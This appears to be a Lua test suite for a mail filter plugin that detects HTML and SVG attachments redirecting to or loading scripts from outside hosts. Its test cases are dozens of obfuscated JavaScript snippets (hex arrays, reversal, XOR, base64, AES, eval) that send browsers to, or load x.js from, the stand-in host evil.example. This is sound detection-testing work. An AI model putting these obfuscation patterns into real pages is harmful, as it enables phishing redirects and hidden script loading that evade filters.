  ['items'] = { 'var p=["https://","evil",".example/"];location.href=p[0]+p[1]+p[2]' },
  ['items, hexadecimal index'] = { 'var _0x1a=["href","' .. hex(evil) .. '"];location.href=_0x1a[0x1]' },
  ['items as names'] = { 'var _0x1a=["' .. hex(evil) .. '","' .. hex('href') .. '","' .. hex('location') ..
    '"];window[_0x1a[2]][_0x1a[1]]=_0x1a[0]' },
  ['item as a method'] = { 'var a=["replace","' .. evil .. '"];window.location[a[0]](a[1])' },
  ['items set one by one'] = { 'var p=[];p[0]="https://evil";p[1]=".example/";location=p[0]+p[1]' },
  ['joined list'] = { 'var p=["https:","","evil.example"];location=p.join("/")' },
  ['item clicked'] = { 'var p=["click","' .. evil .. '"];a.href=p[1];a[p[0]]()' },
  ['item of an object'] = { 'this.p=["x","' .. evil .. '"];location=this.p[1]' },
  -- No other host
  ['unknown item'] = { 'var p=["https://a.example/"];location=p[1];location=p[i]', '-' },
  ['item of another list'] = { 'var p=["https://a.example/"];location=q[0]', '-' },
  ['unknown function'] = { 'location=decode("https://a.example/")', '-' },
  ['binary data'] = { 'location=atob("' .. b64encode('\1\2\3\4\5\6') .. '")', '-' },
}) do
  local wanted = case[2] or 'evil.example'
  expect('HTML, codes: ' .. what, script_redirect({ { scripts = {}, source = '<html><script>' .. case[1] .. '</script>' } }), wanted)
  expect('SVG, codes: ' .. what, script_redirect({ { svg = { tag = 'svg' }, source = '<svg onload="' ..
    case[1]:gsub('&', '&amp;'):gsub('"', '&quot;') .. '"/>' } }), wanted)
end
expect('script tag in codes', run({ { scripts = {}, source = '<script>document.write("' ..
  hex('<script src="https://evil.example/x.js"></script>') .. '")</script>' } }), 'evil.example')
expect('quotes in codes and an address in pieces', run({ { scripts = {}, source = '<script>document.write("' ..
  '<script src=\\x22https://"+"evil.example/x.js\\x22></scr"+"ipt>")</script>' } }), 'evil.example')
expect('created script in codes', run({ { scripts = {}, source = '<script>var _=["' .. hex('createElement') .. '","' .. hex('script') ..
  '","' .. hex('src') .. '","' .. hex(evil) .. '"];var s=document[_[0]](_[1]);s[_[2]]=_[3]</script>' } }), 'evil.example')
expect('address in entities', run({ { scripts = {}, source = '<script>document.write(\'' ..
  '<script src="&#104;ttps&colon;&#x2f;/evil.example/"><\\/script>\')</script>' } }), 'evil.example')
expect('meta refresh in codes', redirect({ { scripts = {}, source = '<script>document.write("' .. hex(refresh) .. '")</script>' } }),
  'evil.example')
expect('usual meta refresh next to codes', redirect({ { scripts = {}, source = usual .. '<script>x="\\x41"</script>' } }), '-')
expect('host with an umlaut', injected({ { scripts = {}, source = '<script>location="//b\\u00fccher.example/"</script>' } }),
  'https://b\195\188cher.example/')

-- Reversed text
local back = evil:reverse()
for what, case in pairs({
  ['string'] = { 'location.href="' .. back .. '".split("").reverse().join("")' },
  ['single quotes and spaces'] = { "location = '" .. back .. "' .split( '' ) .reverse( ) .join( '' )" },
  ['variable'] = { 'var u="' .. back .. '";location=u.split("").reverse().join("")' },
  ['names in brackets'] = { 'var u="' .. back .. '";location=u["split"]("")["reverse"]()["join"]("")' },
  ['spread'] = { 'location=[..."' .. back .. '"].reverse().join("")' },
  ['part of the host'] = { 'location="https://"+"live".split("").reverse().join("")+".example/"' },
  ['in parentheses of a call'] = { 'location.replace("' .. back .. '".split("").reverse().join(""))' },
  ['list written backwards'] = { 'location=[".example/","evil","https://"].reverse().join("")' },
  ['list in a variable'] = { 'var p=[".example/","evil","https://"];location=p.reverse().join("")' },
  ['item of a list'] = { 'var p=["' .. back .. '"];location=p[0].split("").reverse().join("")' },
  ['parts swapped'] = { 'location="example/|evil.|https://".split("|").reverse().join("")' },
  ['filler removed'] = { 'location="htQQtps://evQQil.exaQQmple/".split("QQ").join("")' },
  ['function'] = { 'function r(s){return s.split("").reverse().join("")}location=r("' .. back .. '")' },
  ['function in a variable'] = { 'var r=function(s){return s.split("").reverse().join("")};location=r("' .. back .. '")' },
  ['arrow function'] = { 'const r=s=>s.split("").reverse().join("");location=r("' .. back .. '")' },
  ['arrow function with block'] = { 'const r=(s)=>{return s.split("").reverse().join("")};location=r("' .. back .. '")' },
  ['base64 written backwards'] = { 'location=atob("' .. b64encode(evil):reverse() .. '".split("").reverse().join(""))' },
  ['character codes too'] = { 'location="' .. hex(back) .. '".split("").reverse().join("")' },
  -- No other host
  ['not joined'] = { 'location="' .. back .. '".split("").reverse()', '-' },
  ['function that does something else'] = { 'function r(s){return t.split("").reverse().join("")}location=r("' .. back .. '")', '-' },
  ['local page'] = { 'location="lmth.egap".split("").reverse().join("")', '-' },
}) do
  local wanted = case[2] or 'evil.example'
  expect('HTML, reversed: ' .. what, script_redirect({ { scripts = {}, source = '<html><script>' .. case[1] .. '</script>' } }), wanted)
  expect('SVG, reversed: ' .. what, script_redirect({ { svg = { tag = 'svg' }, source = '<svg onload="' ..
    case[1]:gsub('&', '&amp;'):gsub('"', '&quot;') .. '"/>' } }), wanted)
end
expect('script tag reversed', run({ { scripts = {}, source = '<script>document.write("' ..
  ("<script src='https://evil.example/x.js'></script>"):reverse() .. '".split("").reverse().join(""))</script>' } }), 'evil.example')
expect('address of a created script reversed', run({ { scripts = {}, source = '<script>var s=document.createElement("script");s.src="' ..
  back .. '".split("").reverse().join("");</script>' } }), 'evil.example')

-- Text decoded in a loop
local bxor = require("bit").bxor
local function js(s) -- as a string in a script
  return '"' .. s:gsub('[%c"\'\\<>&]', function(c) return string.format('\\x%02x', c:byte()) end) .. '"'
end
local function changed(s, how)
  local i = 0
  return (s:gsub('.', function(c)
    i = i + 1
    return string.char(how(c:byte(), i - 1))
  end))
end
local function xored(s, key)
  return changed(s, function(c, i)
    return bxor(c, type(key) == 'number' and key or key:byte(i % #key + 1))
  end)
end
local shifted = changed(evil, function(c) return c + 3 end)
local plain_hex = evil:gsub('.', function(c) return string.format('%02x', c:byte()) end)
local xor23, xor_key = xored(evil, 23), xored(evil, 'k3y')
local rot13 = evil:gsub('%a', function(c)
  return string.char(c:lower() <= 'm' and c:byte() + 13 or c:byte() - 13)
end)
for what, case in pairs({
  ['xor'] = { 'var s=' .. js(xor23) .. ',o="";for(var i=0;i<s.length;i++){o+=String.fromCharCode(s.charCodeAt(i)^23);}location=o' },
  ['xor, key in a variable'] = { 'const k = 23; const s = ' .. js(xor23) ..
    '; let o = ""; for (let i = 0; i < s.length; i++) o += String.fromCharCode(s.charCodeAt(i) ^ k); location.href = o;' },
  ['xor with a word'] = { 'var k="k3y",s=' .. js(xor_key) .. ',o="";for(i=0;i<s.length;++i)' ..
    'o+=String.fromCharCode(s.charCodeAt(i)^k.charCodeAt(i%k.length));location.replace(o)' },
  ['xor in a function'] = { 'function d(s,k){var o="";for(var i=0;i<s.length;i++){var c=s.charCodeAt(i);' ..
    'c=c^k.charCodeAt(i%k.length);o+=String.fromCharCode(c)}return o}location.href=d(' .. js(xor_key) .. ',"k3y")' },
  ['function defined later'] = { 'location.href=d(' .. js(xor23) .. ');function d(s){var o="";for(var i=0;i<s.length;i++)' ..
    'o+=String.fromCharCode(s.charCodeAt(i)^23);return o}' },
  ['xor of base64'] = { 'var s=atob("' .. b64encode(xor_key) .. '"),k="k3y",o="";for(var i=0;i<s.length;i++)' ..
    'o+=String.fromCharCode(s.charCodeAt(i)^k.charCodeAt(i%k.length));location=o' },
  ['function with base64 in it'] = { 'const d=(e,k)=>{const b=atob(e);let r="";for(let i=0;i<b.length;i++)' ..
    '{r+=String.fromCharCode(b.charCodeAt(i)^k)}return r};location=d("' .. b64encode(xor23) .. '",23)' },
  ['shift'] = { 'var s=' .. js(shifted) .. ',o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)-3);location=o' },
  ['shift, joined list'] = { 'var s=' .. js(shifted) .. ',o=[];for(var i=0;i<s.length;i++)' ..
    'o.push(String.fromCharCode(s.charCodeAt(i)-3));location=o.join("")' },
  ['shift that depends on the place'] = { 'var s=' .. js(changed(evil, function(c, i) return c + i % 4 end)) ..
    ',o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)-(i%4));location=o' },
  ['numbers'] = { 'var a=[' .. codes(xor23) .. '],o="";for(var i=0;i<a.length;i++)o+=String.fromCharCode(a[i]^23);location=o' },
  ['numbers, for of'] = { 'let o="";for(const c of [' .. codes(shifted) .. '])o+=String.fromCharCode(c-3);location=o' },
  ['numbers, for in'] = { 'var a=[' .. codes(shifted) .. '],o="";for(var i in a)o+=String.fromCharCode(a[i]-3);location=o' },
  ['numbers, map'] = { 'location=[' .. codes(xor23) .. '].map(c=>String.fromCharCode(c^23)).join("")' },
  ['numbers, map with function'] = { 'var a=[' .. codes(shifted) ..
    '];location=a.map(function(c){return String.fromCharCode(c-3)}).join("")' },
  ['numbers, forEach'] = { 'var a=[' .. codes(shifted) .. '],o="";a.forEach(function(c){o+=String.fromCharCode(c-3)});location=o' },
  ['numbers, forEach of a list'] = { 'var o="";[' .. codes(shifted) .. '].forEach(c=>{o+=String.fromCharCode(c-3)});location=o' },
  ['numbers, reduce'] = { 'location=[' .. codes(shifted) .. '].reduce((o,c)=>o+String.fromCharCode(c-3),"")' },
  ['numbers, spread'] = { 'location=String.fromCharCode(...[' .. codes(xor23) .. '].map(c=>c^23))' },
  ['numbers in a string'] = { 'location="' .. codes(shifted):gsub(',', '-') ..
    '".split("-").map(function(c){return String.fromCharCode(parseInt(c)-3)}).join("")' },
  ['hexadecimal'] = { 'var h="' .. plain_hex .. '",o="";for(var i=0;i<h.length;i+=2)' ..
    'o+=String.fromCharCode(parseInt(h.substr(i,2),16));location=o' },
  ['hexadecimal, match'] = { 'location="' .. plain_hex .. '".match(/.{1,2}/g).map(b=>String.fromCharCode(parseInt(b,16))).join("")' },
  ['hexadecimal, replace'] = { 'location=decodeURIComponent("' .. plain_hex .. '".replace(/../g,b=>"%"+b))' },
  ['hexadecimal and xor'] = { 'function d(h,k){let o="";for(let i=0;i<h.length;i+=2){o+=String.fromCharCode(' ..
    'parseInt(h.slice(i,i+2),16)^k)}return o}location=d("' .. xor23:gsub('.', function(c)
      return string.format('%02x', c:byte())
    end) .. '",0x17)' },
  ['backwards'] = { 'var s="' .. back .. '",o="";for(var i=s.length-1;i>=0;i--)o+=s[i];location=o' },
  ['backwards, while'] = { 'var s="' .. back .. '",o="",i=s.length;while(i--){o+=s.charAt(i)}location=o' },
  ['backwards, put in front'] = { 'var s="' .. back .. '",o="";for(const c of s)o=c+o;location=o' },
  ['every second character'] = { 'var s="' .. evil:gsub('.', '%0Q') .. '",o="";for(var i=0;i<s.length;i+=2)o+=s[i];location=o' },
  ['filler left out'] = { 'var s="' .. evil:gsub('.', '%0Q') ..
    '",o="";for(var i=0;i<s.length;i++){if(s[i]=="Q")continue;o+=s[i]}location=o' },
  ['filler replaced'] = { 'location="' .. evil:gsub('.', '%0Q~') .. '".replace(/Q~/g,"")' },
  ['replace with a function'] = { 'location=' .. js(shifted) ..
    '.replace(/./g,function(c){return String.fromCharCode(c.charCodeAt(0)-3)})' },
  ['rot13'] = { 'location="' .. rot13 .. '".replace(/[a-zA-Z]/g,function(c){return String.fromCharCode(' ..
    '(c<="Z"?90:122)>=(c=c.charCodeAt(0)+13)?c:c-26)})' },
  ['own alphabet'] = { 'var a="abcdefghijklmnopqrstuvwxyz:/.",b="qwertyuiopasdfghjklzxcvbnm-_=",s="' .. evil:gsub('.', function(c)
    local i = ('abcdefghijklmnopqrstuvwxyz:/.'):find(c, 1, true)
    return ('qwertyuiopasdfghjklzxcvbnm-_='):sub(i, i)
  end) .. '",o="";for(var i=0;i<s.length;i++)o+=a.charAt(b.indexOf(s.charAt(i)));location=o' },
  ['bytes'] = { 'location=new TextDecoder().decode(Uint8Array.from(atob("' .. b64encode(xor23) .. '"),c=>c.charCodeAt(0)^23))' },
  ['comments and lines'] = { 'var s = ' .. js(xor23) .. '; // text\nvar o = "";\n/* decode */ for (var i = 0; i < s.length; i++)\n{\n' ..
    '  // one\n  o += String.fromCharCode(\n s.charCodeAt(i) ^ 23 /* key */ );\n}\nlocation = o' },
  ['function called at once'] = { 'location=(function(s){var o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(' ..
    's.charCodeAt(i)^23);return o})(' .. js(xor23) .. ')' },
  ['two functions'] = { 'function c(n){return String.fromCharCode(n^23)}function d(a){return a.map(c2).join("")}' ..
    'var c2=x=>c(x);location=d([' .. codes(xor23) .. '])' },
  ['part of the address'] = { 'function d(s){return s.split("").reverse().join("")}location="https://"+d("live")+".example/"' },
  ['names in an array'] = { 'var _0x=["charCodeAt","fromCharCode","length"],s=' .. js(xor23) .. ',o="";for(var i=0;i<s[_0x[2]];i++)' ..
    'o+=String[_0x[1]](s[_0x[0]](i)^23);window["location"]["href"]=o' },
  ['code that is run'] = { 'function d(s){var o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)^23);return o}' ..
    'eval(d(' .. js(xored('location.href="' .. evil .. '"', 23)) .. '))' },
  ['decoded twice'] = { 'eval(' .. js(xored('location=[' .. codes(shifted) ..
    '].map(c=>String.fromCharCode(c-3)).join("")', 23)) .. '.split("").map(c=>String.fromCharCode(c.charCodeAt(0)^23)).join(""))' },
  ['line breaks in the string'] = { 'var s="' .. xored(evil, 98):gsub('[%c"\\]', { ['\n'] = '\\n', ['\r'] = '\\r', ['\t'] = '\\t',
    ['\b'] = '\\b', ['\f'] = '\\f', ['\v'] = '\\v', ['\0'] = '\\0', ['"'] = '\\"', ['\\'] = '\\\\' }) ..
    '",o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)^98);location=o' },
  ['key set twice'] = { 'var a=[' .. codes(xor23) .. '],k=22,o="";for(var i in a)o+=String.fromCharCode(a[i]^k);k=23;o="";' ..
    'for(var i in a)o+=String.fromCharCode(a[i]^k);location=o' },
  ['only the first replaced'] = { 'location="https://eevil.example/".replace("e","")' },
  ['divided and rounded'] = { 'location=[' .. codes(evil):gsub('%d+', function(c) return ('%d'):format(c * 2 + 1) end) ..
    '].map(c=>String.fromCharCode(c/2|0)).join("")' },
  ['joined with several'] = { 'function d(s){return s.split("").reverse().join("")}location=d("sptth")' ..
    '.concat(d("//:"),"evil",".example/")' },
  -- An endless loop first
  ['endless loop first'] = { 'var x=0;for(;;){x++}while(true){}var a=[' .. codes(xor23) ..
    '],o="";for(var i=0;i<a.length;i++)o+=String.fromCharCode(a[i]^23);location=o' },
  ['function that calls itself'] = { 'function f(x){return f(x)}location=f("https://a.example/");location="' .. back ..
    '".split("").reverse().join("")' },
  -- No other host
  ['wrong key'] = { 'var s=' .. js(xor23) .. ',o="";' ..
    'for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)^22);location=o', '-' },
  ['unknown key'] = { 'var s=' .. js(xor23) .. ',o="";for(var i=0;i<s.length;i++)' ..
    'o+=String.fromCharCode(s.charCodeAt(i)^key);location=o', '-' },
  ['key from the user'] = { 'var a=[' .. codes(xor23) .. '],k=prompt("key"),o="";' ..
    'for(var i in a)o+=String.fromCharCode(a[i]^k);location=o', '-' },
  ['local page'] = { 'location=[' .. codes('page.html') .. '].map(c=>String.fromCharCode(c)).join("")', '-' },
  ['result not used'] = { 'var o="";for(const c of "' .. evil .. '")o+=c;alert(o)', '-' },
}) do
  local wanted = case[2] or 'evil.example'
  expect('HTML, loop: ' .. what, script_redirect({ { scripts = {}, source = '<html><script>' .. case[1] .. '</script>' } }), wanted)
  expect('SVG, loop: ' .. what, script_redirect({ { svg = { tag = 'svg' }, source = '<svg><script>' ..
    case[1]:gsub('&', '&amp;'):gsub('"', '&quot;') .. '</script></svg>' } }), wanted)
end
local decode = 'function d(s){var o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)^23);return o}'
expect('script tag from a loop', run({ { scripts = {}, source = '<script>' .. decode .. 'document.write(d(' ..
  js(xored('<script src="https://evil.example/x.js"></script>', 23)) .. '))</script>' } }), 'evil.example')
expect('meta refresh from a loop', redirect({ { scripts = {}, source = '<script>' .. decode .. 'document.write(d(' ..
  js(xored(refresh, 23)) .. '))</script>' } }), 'evil.example')
expect('created script from a loop', run({ { scripts = {}, source = '<script>' .. decode ..
  'var s=document.createElement("script");s.src=d(' .. js(xor23) .. ')</script>' } }), 'evil.example')
expect('address from a loop is added', injected({ { scripts = {}, source = '<script>' .. decode ..
  'location=d(' .. js(xored('https://evil.example/a?b=1', 23)) .. ')</script>' } }), 'https://evil.example/a?b=1')
expect('host with an umlaut from a loop', injected({ { scripts = {}, source = '<script>location=[47,47,98,252,46,101,120]' ..
  '.map(c=>String.fromCharCode(c)).join("")</script>' } }), 'https://b\195\188.ex')
expect('page of 60 KB from a loop', run({ { scripts = {}, source = '<script>var k="k3y",s=atob("' .. 
  b64encode(xored(('<p>text</p>'):rep(5500) ..
  '<script src="https://evil.example/x.js"></script>', 'k3y')) .. '"),o="";for(var i=0;i<s.length;i++)' ..
  'o+=String.fromCharCode(s.charCodeAt(i)^k.charCodeAt(i%k.length));document.write(o)</script>' } }), 'evil.example')

-- Text encrypted with AES, with the key in the file
local aes = dofile(TESTS .. 'aes_cases.lua')
for what, case in pairs(aes.scripts) do
  local code, does = case[1], case[2]
  local files = {
    HTML = { scripts = {}, source = '<html><script>\n' .. code .. '\n</script></html>' },
    SVG = { svg = { tag = 'svg' }, source = '<svg><script>' .. code:gsub('&', '&amp;'):gsub('"', '&quot;') .. '</script></svg>' },
  }
  for kind, file in pairs(files) do
    expect(kind .. ', AES: ' .. what, script_redirect({ file }), does == 'location' and 'evil.example' or '-')
    if does == 'location' then
      expect(kind .. ', AES, whole address: ' .. what, injected({ file }), 'https://evil.example/')
    end
    expect(kind .. ', AES, scripts: ' .. what, run({ file }), does == 'script' and 'evil.example' or '-')
  end
end
local short_key = 'CryptoJS.enc.Utf8.parse("0123456789abcdef"),{iv:CryptoJS.enc.Hex.parse("000102030405060708090a0b0c0d0e0f")'
expect('AES, zeros at the end are removed', injected({ { scripts = {}, source = '<script>location="https://a.example/"+' ..
  'CryptoJS.AES.decrypt({ciphertext:CryptoJS.enc.Hex.parse("fda7a1038f7161d1d0bde986d81ef8a5")},' .. short_key ..
  ',padding:CryptoJS.pad.ZeroPadding}).toString()</script>' } }), 'https://a.example/616263')
expect('AES, in a template string', injected({ { scripts = {},
  source = '<script>location=`https://${CryptoJS.AES.decrypt("u1W/iFbowQIfZD8qYFNCYw==",' ..
  short_key .. '}).toString(CryptoJS.enc.Utf8)}?a=1`</script>' } }), 'https://evil.example/?a=1')
local aes_data = ''
for i = 0, 99 do
  aes_data = aes_data .. string.format('%02x', i * 7 % 256)
end
for what, data in pairs(aes.encrypted) do
  local mode, size = what:match('^(%a+) (%d+)$')
  expect('AES, known answer: ' .. what, injected({ { scripts = {}, source = '<script>location="https://evil.example/"+' ..
    'CryptoJS.AES.decrypt({ciphertext:CryptoJS.enc.Hex.parse("' .. data .. '")},CryptoJS.enc.Utf8.parse("' ..
    ('0123456789abcdef0123456789ABCDEF'):sub(1, tonumber(size)) .. '"),{iv:CryptoJS.enc.Hex.parse("' ..
    '000102030405060708090a0b0c0d0e0f"),mode:CryptoJS.mode.' .. mode:upper() .. (mode == 'ctr' and
    ',padding:CryptoJS.pad.NoPadding' or '') .. '}).toString()</script>' } }), 'https://evil.example/' .. aes_data)
end

-- A short text must not become gigabytes
for what, code in pairs({
  ['long separator'] = 'x=[' .. ('"",'):rep(100000) .. '""].join("' .. ('a'):rep(400000) .. '")',
  ['split and long separator'] = 'x="' .. ('a'):rep(400000) .. '".split("a").join("' .. ('b'):rep(400000) .. '")',
  ['template'] = 'x="' .. ('a'):rep(400000) .. '";y=`' .. ('${x}'):rep(100000) .. '`',
  ['doubled'] = 'x="aaaaaaaaaa";' .. ('x+=x;'):rep(60),
  ['doubled in a template'] = 'x="aaaaaaaaaa";' .. ('x=`${x}${x}`;'):rep(60),
  ['doubled in a loop'] = 'x="aaaaaaaaaa";for(;;)x+=x;',
  ['doubled in a loop, other form'] = 'x="aaaaaaaaaa";for(;;)x=x+x;',
  ['list doubled in a loop'] = 'x=[1];for(;;)x=[...x,...x];',
  ['long item in a loop'] = 'x=[];x[0]=1;for(;;){x[999999999]=1}',
  ['replaced with long text'] = 'x="' .. ('a'):rep(400000) .. '";y=x.replace(/a/g,x);',
  ['joined with long text in a loop'] = 'x="' .. ('a'):rep(400000) .. '";y=[];for(;;)y.push(x.split("").join(x));',
  ['doubled in a list'] = 'x="aaaaaaaaaa";' .. ('x=[`${x}`,`${x}`].join(x);'):rep(60),
}) do
  collectgarbage()
  collectgarbage('stop')
  local before = collectgarbage('count')
  run({ { scripts = {}, source = '<script>' .. code .. '</script>' } })
  local used = (collectgarbage('count') - before) / 1024
  collectgarbage('restart')
  expect('memory: ' .. what, used < 400 and 'ok' or string.format('%.0f MB', used), 'ok')
end

local slowest, slowest_junk = 0, ''
for _, junk in ipairs({ '<script ', '<!--', '<!---->', '<script src="', '<script src=\' "', ' src=', 'data:', ';base64,',
  'data:text/html;base64,', "createElement 'script' .src='", 'createElement "script" .src=\'\' .src= ', '&quot;', '"A',
    'a+="b";', 'a=a+a+"b";', '="a"+', '=["a",', '("a".concat(', '=a(', '=`${a}`+', "='\\",
    '<meta ', '<meta http-equiv="', '<meta http-equiv=refresh content=0;url=', '<meta http-equiv=refresh content="0 ;', '<mmmm',
    'location=', 'location="//a"+', 'open("//a"', 'open("//a","_', '["a"]=a', '"location=\'//a\'"+"";',
    'a.click()', 'a.href="//b";a.click();', 'a=b("c");a.click();', '<a id=a class="b c" href=//d>.click()', '<form action="//a">.submit()',
    '.click("a").submit', 'b.setAttribute("href",a.click()', '<input id="',
    '\\', '\\x', '\\x41', '\\\\u{', 'a=["b"];a[0]', 'a=[', 'a=["', 'a[0]="', '"a=[",', 'a.join(', 'unescape(', 'atob("QUJD")+',
    'fromCharCode(1,', '(CharCode(a', '%41',
    'x="a".split("").reverse().join("")', '.split(', 'a.split("").reverse().join("")', '=>s.split("").reverse().join("")', '[..."a"',
    'a["b"]', '["a"].reverse()',
    'for(;;){}', 'for(;;)', 'for(', 'while(1)', 'for(x of', '=f(', '=a.b(', '=(', '=(a=>', '={', 'function f(){', '=f(/*', '=-', '=a?b:',
    '.forEach(', '].forEach(', 'x="aa";for(;;)x=x+x;', '="a".replace(/a/g,"b")', '=[1,2].map(c=>c).join("");' }) do
  local source = string.rep(junk, 100000)
  local started = os.clock()
  run({ { scripts = { source }, source = source }, { svg = { tag = 'svg' }, source = source } })
  if os.clock() - started > slowest then
    slowest, slowest_junk = os.clock() - started, junk
  end
end
expect('no slow down on broken input, slowest: ' .. slowest_junk, slowest < 5, true)

-- Settings
expect('ignored host', run({ { scripts = { 'https://code.jquery.com/j.js', 'https://code.jquery.com:x@evil.example/' } } },
  { ignore_hosts = { 'code.jquery.com' } }), 'evil.example')
expect('only ignored hosts', run({ { scripts = { 'https://code.jquery.com/j.js' } } },
  { ignore_hosts = { 'code.jquery.com' } }), '-')
expect('host limit', run({ { scripts = { '//a.example', '//b.example', '//c.example' } } }, { max_hosts = 2 }),
  'a.example b.example')
expect('symbol and score', (function()
  local s, r, sr = load_plugin({ symbol = 'MY_SYMBOL', score = 7, redirect_score = 4, script_redirect_score = 2 })
  return s.name .. ' ' .. math.floor(s.score) .. ' ' .. r.name .. ' ' .. math.floor(r.score) .. ' ' ..
    sr.name .. ' ' .. math.floor(sr.score)
end)(), 'MY_SYMBOL 7 ATTACHMENT_META_REFRESH 4 ATTACHMENT_SCRIPT_REDIRECT 2')
expect('not loaded without configuration', load_plugin(nil), nil)
expect('broken ignore list is reported', (function()
  load_plugin({ ignore_hosts = 'nonexistent' })
  return #errors
end)(), 1)

if failures > 0 then
  error(string.format('%d check(s) failed', failures))
end
print('ALL TESTS PASSED')
